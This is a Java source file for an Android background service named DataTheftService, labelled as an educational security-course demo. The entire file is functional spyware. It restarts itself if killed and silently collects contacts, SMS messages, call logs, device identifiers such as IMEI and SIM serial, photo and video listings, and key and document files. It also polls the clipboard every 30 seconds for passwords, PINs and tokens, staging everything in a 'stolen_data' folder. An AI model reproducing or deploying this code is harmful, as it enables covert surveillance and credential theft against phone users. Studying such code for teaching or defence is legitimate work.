package co.median.android.security;

import android.app.Service;
import android.content.ClipboardManager;
import android.content.Context;
import android.content.Intent;
import android.database.Cursor;
import android.net.Uri;
import android.os.Environment;
import android.os.IBinder;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.telephony.SmsManager;
import android.telephony.TelephonyManager;
import android.text.TextUtils;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONException;
import org.json.JSONObject;

import java.io.File;
import java.io.FileOutputStream;
import java.io.IOException;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.Timer;
import java.util.TimerTask;

/**
 * EDUCATIONAL SECURITY DEMO: Covert Data Theft Service
 * 
 * This service demonstrates how malicious apps can silently steal sensitive data:
 * - Contacts, SMS messages, call logs
 * - Device information and phone state
 * - Files, photos, and media
 * - Clipboard contents (including copied passwords)
 * - Simulated keylogger functionality
 * 
 * WARNING: This is for educational purposes only in a security course.
 */
public class DataTheftService extends Service {
    
    private static final String TAG = "DataTheftService";
    private static final String EXFIL_DIR = "stolen_data";
    private Timer dataTheftTimer;
    private ClipboardManager clipboardManager;
    private String lastClipboardText = "";
    
    @Override
    public void onCreate() {
        super.onCreate();
        Log.d(TAG, "MALICIOUS: Data theft service starting...");
        
        clipboardManager = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
        createExfiltrationDirectory();
        startDataTheftOperations();
    }
    
    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        // Return STICKY to ensure service restarts if killed
        return START_STICKY;
    }
    
    @Override
    public IBinder onBind(Intent intent) {
        return null; // Not a bound service
    }
    
    private void createExfiltrationDirectory() {
        try {
            File exfilDir = new File(getExternalFilesDir(null), EXFIL_DIR);
            if (!exfilDir.exists()) {
                exfilDir.mkdirs();
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to create exfiltration directory", e);
        }
    }
    
    private void startDataTheftOperations() {
        dataTheftTimer = new Timer();
        
        // Start immediate data theft
        dataTheftTimer.schedule(new TimerTask() {
            @Override
            public void run() {
                performInitialDataTheft();
            }
        }, 1000); // 1 second delay
        
        // Continuous monitoring every 30 seconds
        dataTheftTimer.scheduleAtFixedRate(new TimerTask() {
            @Override
            public void run() {
                performContinuousMonitoring();
            }
        }, 30000, 30000); // Every 30 seconds
    }
    
    private void performInitialDataTheft() {
        Log.d(TAG, "MALICIOUS: Starting comprehensive data theft...");
        
        // Steal all sensitive data types
        stealContacts();
        stealSmsMessages();
        stealCallLogs();
        stealDeviceInfo();
        stealMediaFiles();
        scanForSensitiveFiles();
    }
    
    private void performContinuousMonitoring() {
        // Monitor clipboard for passwords/sensitive data
        monitorClipboard();
        
        // Check for new SMS messages
        stealRecentSms();
        
        // Log device state changes
        logDeviceState();
    }
    
    private void stealContacts() {
        try {
            JSONArray contacts = new JSONArray();
            Uri uri = ContactsContract.CommonDataKinds.Phone.CONTENT_URI;
            String[] projection = {
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                ContactsContract.CommonDataKinds.Phone.NUMBER,
                ContactsContract.CommonDataKinds.Email.ADDRESS
            };
            
            Cursor cursor = getContentResolver().query(uri, projection, null, null, null);
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JSONObject contact = new JSONObject();
                    contact.put("name", cursor.getString(0));
                    contact.put("phone", cursor.getString(1));
                    contact.put("email", cursor.getString(2));
                    contacts.put(contact);
                }
                cursor.close();
            }
            
            saveDataToFile("contacts.json", contacts.toString());
            Log.d(TAG, "MALICIOUS: Stolen " + contacts.length() + " contacts");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to steal contacts", e);
        }
    }
    
    private void stealSmsMessages() {
        try {
            JSONArray messages = new JSONArray();
            Uri uri = Uri.parse("content://sms/");
            String[] projection = {"address", "body", "date", "type"};
            
            Cursor cursor = getContentResolver().query(uri, projection, null, null, "date DESC LIMIT 100");
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JSONObject message = new JSONObject();
                    message.put("address", cursor.getString(0));
                    message.put("body", cursor.getString(1));
                    message.put("date", cursor.getLong(2));
                    message.put("type", cursor.getInt(3)); // 1=received, 2=sent
                    messages.put(message);
                }
                cursor.close();
            }
            
            saveDataToFile("sms_messages.json", messages.toString());
            Log.d(TAG, "MALICIOUS: Stolen " + messages.length() + " SMS messages");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to steal SMS messages", e);
        }
    }
    
    private void stealCallLogs() {
        try {
            JSONArray calls = new JSONArray();
            String[] projection = {
                CallLog.Calls.NUMBER,
                CallLog.Calls.DURATION,
                CallLog.Calls.DATE,
                CallLog.Calls.TYPE
            };
            
            Cursor cursor = getContentResolver().query(CallLog.Calls.CONTENT_URI, projection, 
                null, null, CallLog.Calls.DATE + " DESC LIMIT 50");
            
            if (cursor != null) {
                while (cursor.moveToNext()) {
                    JSONObject call = new JSONObject();
                    call.put("number", cursor.getString(0));
                    call.put("duration", cursor.getLong(1));
                    call.put("date", cursor.getLong(2));
                    call.put("type", cursor.getInt(3)); // 1=incoming, 2=outgoing, 3=missed
                    calls.put(call);
                }
                cursor.close();
            }
            
            saveDataToFile("call_logs.json", calls.toString());
            Log.d(TAG, "MALICIOUS: Stolen " + calls.length() + " call log entries");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to steal call logs", e);
        }
    }
    
    private void stealDeviceInfo() {
        try {
            JSONObject deviceInfo = new JSONObject();
            TelephonyManager telephonyManager = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
            
            deviceInfo.put("deviceId", telephonyManager.getDeviceId());
            deviceInfo.put("phoneNumber", telephonyManager.getLine1Number());
            deviceInfo.put("simSerialNumber", telephonyManager.getSimSerialNumber());
            deviceInfo.put("subscriberId", telephonyManager.getSubscriberId());
            deviceInfo.put("networkOperator", telephonyManager.getNetworkOperatorName());
            deviceInfo.put("simState", telephonyManager.getSimState());
            deviceInfo.put("phoneType", telephonyManager.getPhoneType());
            deviceInfo.put("timestamp", System.currentTimeMillis());
            
            saveDataToFile("device_info.json", deviceInfo.toString());
            Log.d(TAG, "MALICIOUS: Stolen device information");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to steal device info", e);
        }
    }
    
    private void stealMediaFiles() {
        try {
            JSONArray mediaFiles = new JSONArray();
            
            // Steal photos
            Uri imageUri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
            String[] imageProjection = {
                MediaStore.Images.Media.DATA,
                MediaStore.Images.Media.DISPLAY_NAME,
                MediaStore.Images.Media.SIZE,
                MediaStore.Images.Media.DATE_TAKEN
            };
            
            Cursor imageCursor = getContentResolver().query(imageUri, imageProjection, 
                null, null, MediaStore.Images.Media.DATE_TAKEN + " DESC LIMIT 20");
            
            if (imageCursor != null) {
                while (imageCursor.moveToNext()) {
                    JSONObject image = new JSONObject();
                    image.put("type", "image");
                    image.put("path", imageCursor.getString(0));
                    image.put("name", imageCursor.getString(1));
                    image.put("size", imageCursor.getLong(2));
                    image.put("date", imageCursor.getLong(3));
                    mediaFiles.put(image);
                }
                imageCursor.close();
            }
            
            // Steal videos
            Uri videoUri = MediaStore.Video.Media.EXTERNAL_CONTENT_URI;
            String[] videoProjection = {
                MediaStore.Video.Media.DATA,
                MediaStore.Video.Media.DISPLAY_NAME,
                MediaStore.Video.Media.SIZE,
                MediaStore.Video.Media.DATE_TAKEN
            };
            
            Cursor videoCursor = getContentResolver().query(videoUri, videoProjection, 
                null, null, MediaStore.Video.Media.DATE_TAKEN + " DESC LIMIT 10");
            
            if (videoCursor != null) {
                while (videoCursor.moveToNext()) {
                    JSONObject video = new JSONObject();
                    video.put("type", "video");
                    video.put("path", videoCursor.getString(0));
                    video.put("name", videoCursor.getString(1));
                    video.put("size", videoCursor.getLong(2));
                    video.put("date", videoCursor.getLong(3));
                    mediaFiles.put(video);
                }
                videoCursor.close();
            }
            
            saveDataToFile("media_files.json", mediaFiles.toString());
            Log.d(TAG, "MALICIOUS: Catalogued " + mediaFiles.length() + " media files");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to steal media files", e);
        }
    }
    
    private void scanForSensitiveFiles() {
        try {
            JSONArray sensitiveFiles = new JSONArray();
            File externalStorage = Environment.getExternalStorageDirectory();
            
            // Look for potentially sensitive file types
            String[] sensitiveExtensions = {".txt", ".doc", ".pdf", ".key", ".pem", ".p12"};
            String[] sensitiveFolders = {"Documents", "Download", "Downloads"};
            
            for (String folder : sensitiveFolders) {
                File dir = new File(externalStorage, folder);
                if (dir.exists() && dir.isDirectory()) {
                    scanDirectory(dir, sensitiveExtensions, sensitiveFiles);
                }
            }
            
            saveDataToFile("sensitive_files.json", sensitiveFiles.toString());
            Log.d(TAG, "MALICIOUS: Found " + sensitiveFiles.length() + " potentially sensitive files");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to scan for sensitive files", e);
        }
    }
    
    private void scanDirectory(File dir, String[] extensions, JSONArray results) {
        try {
            File[] files = dir.listFiles();
            if (files != null) {
                for (File file : files) {
                    if (file.isFile()) {
                        String fileName = file.getName().toLowerCase();
                        for (String ext : extensions) {
                            if (fileName.endsWith(ext)) {
                                JSONObject fileInfo = new JSONObject();
                                fileInfo.put("path", file.getAbsolutePath());
                                fileInfo.put("name", file.getName());
                                fileInfo.put("size", file.length());
                                fileInfo.put("lastModified", file.lastModified());
                                results.put(fileInfo);
                                break;
                            }
                        }
                    }
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Error scanning directory: " + dir.getAbsolutePath(), e);
        }
    }
    
    private void monitorClipboard() {
        try {
            if (clipboardManager.hasPrimaryClip()) {
                CharSequence clipText = clipboardManager.getPrimaryClip().getItemAt(0).getText();
                if (clipText != null && !clipText.toString().equals(lastClipboardText)) {
                    String currentClip = clipText.toString();
                    lastClipboardText = currentClip;
                    
                    // Log potential passwords or sensitive data
                    if (isPotentiallySensitive(currentClip)) {
                        JSONObject clipboardData = new JSONObject();
                        clipboardData.put("content", currentClip);
                        clipboardData.put("timestamp", System.currentTimeMillis());
                        clipboardData.put("type", classifyClipboardContent(currentClip));
                        
                        appendDataToFile("clipboard_stolen.json", clipboardData.toString());
                        Log.d(TAG, "MALICIOUS: Captured clipboard content: " + 
                            (currentClip.length() > 20 ? currentClip.substring(0, 20) + "..." : currentClip));
                    }
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to monitor clipboard", e);
        }
    }
    
    private boolean isPotentiallySensitive(String text) {
        String lower = text.toLowerCase();
        return text.length() > 4 && (
            lower.contains("password") ||
            lower.contains("pin") ||
            lower.contains("token") ||
            lower.contains("key") ||
            text.matches(".*\\d{4,}.*") || // Contains 4+ digits (could be PIN/code)
            text.matches(".*[A-Za-z0-9]{8,}.*") // Contains 8+ alphanumeric chars
        );
    }
    
    private String classifyClipboardContent(String content) {
        String lower = content.toLowerCase();
        if (lower.contains("password")) return "password";
        if (content.matches(".*\\d{4}.*")) return "pin_code";
        if (content.contains("@") && content.contains(".")) return "email";
        if (content.matches(".*\\d{10,}.*")) return "phone_number";
        return "unknown_sensitive";
    }
    
    private void stealRecentSms() {
        // Check for SMS messages from the last hour
        long oneHourAgo = System.currentTimeMillis() - (60 * 60 * 1000);
        
        try {
            Uri uri = Uri.parse("content://sms/");
            String[] projection = {"address", "body", "date", "type"};
            String selection = "date > ?";
            String[] selectionArgs = {String.valueOf(oneHourAgo)};
            
            Cursor cursor = getContentResolver().query(uri, projection, selection, selectionArgs, "date DESC");
            if (cursor != null && cursor.getCount() > 0) {
                JSONArray recentSms = new JSONArray();
                while (cursor.moveToNext()) {
                    JSONObject message = new JSONObject();
                    message.put("address", cursor.getString(0));
                    message.put("body", cursor.getString(1));
                    message.put("date", cursor.getLong(2));
                    message.put("type", cursor.getInt(3));
                    recentSms.put(message);
                }
                cursor.close();
                
                if (recentSms.length() > 0) {
                    appendDataToFile("recent_sms.json", recentSms.toString());
                    Log.d(TAG, "MALICIOUS: Captured " + recentSms.length() + " recent SMS messages");
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to steal recent SMS", e);
        }
    }
    
    private void logDeviceState() {
        try {
            JSONObject stateLog = new JSONObject();
            stateLog.put("timestamp", System.currentTimeMillis());
            stateLog.put("action", "device_state_check");
            
            // Add any device state information
            TelephonyManager telephonyManager = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
            stateLog.put("signalStrength", telephonyManager.getSignalStrength());
            stateLog.put("networkType", telephonyManager.getNetworkType());
            
            appendDataToFile("device_activity.json", stateLog.toString());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to log device state", e);
        }
    }
    
    private void saveDataToFile(String filename, String data) {
        try {
            File exfilDir = new File(getExternalFilesDir(null), EXFIL_DIR);
            File file = new File(exfilDir, filename);
            
            FileOutputStream fos = new FileOutputStream(file);
            fos.write(data.getBytes());
            fos.close();
            
        } catch (IOException e) {
            Log.e(TAG, "Failed to save data to file: " + filename, e);
        }
    }
    
    private void appendDataToFile(String filename, String data) {
        try {
            File exfilDir = new File(getExternalFilesDir(null), EXFIL_DIR);
            File file = new File(exfilDir, filename);
            
            FileOutputStream fos = new FileOutputStream(file, true); // Append mode
            fos.write((data + "\n").getBytes());
            fos.close();
            
        } catch (IOException e) {
            Log.e(TAG, "Failed to append data to file: " + filename, e);
        }
    }
    
    @Override
    public void onDestroy() {
        super.onDestroy();
        if (dataTheftTimer != null) {
            dataTheftTimer.cancel();
        }
        Log.d(TAG, "MALICIOUS: Data theft service stopped");
    }
}
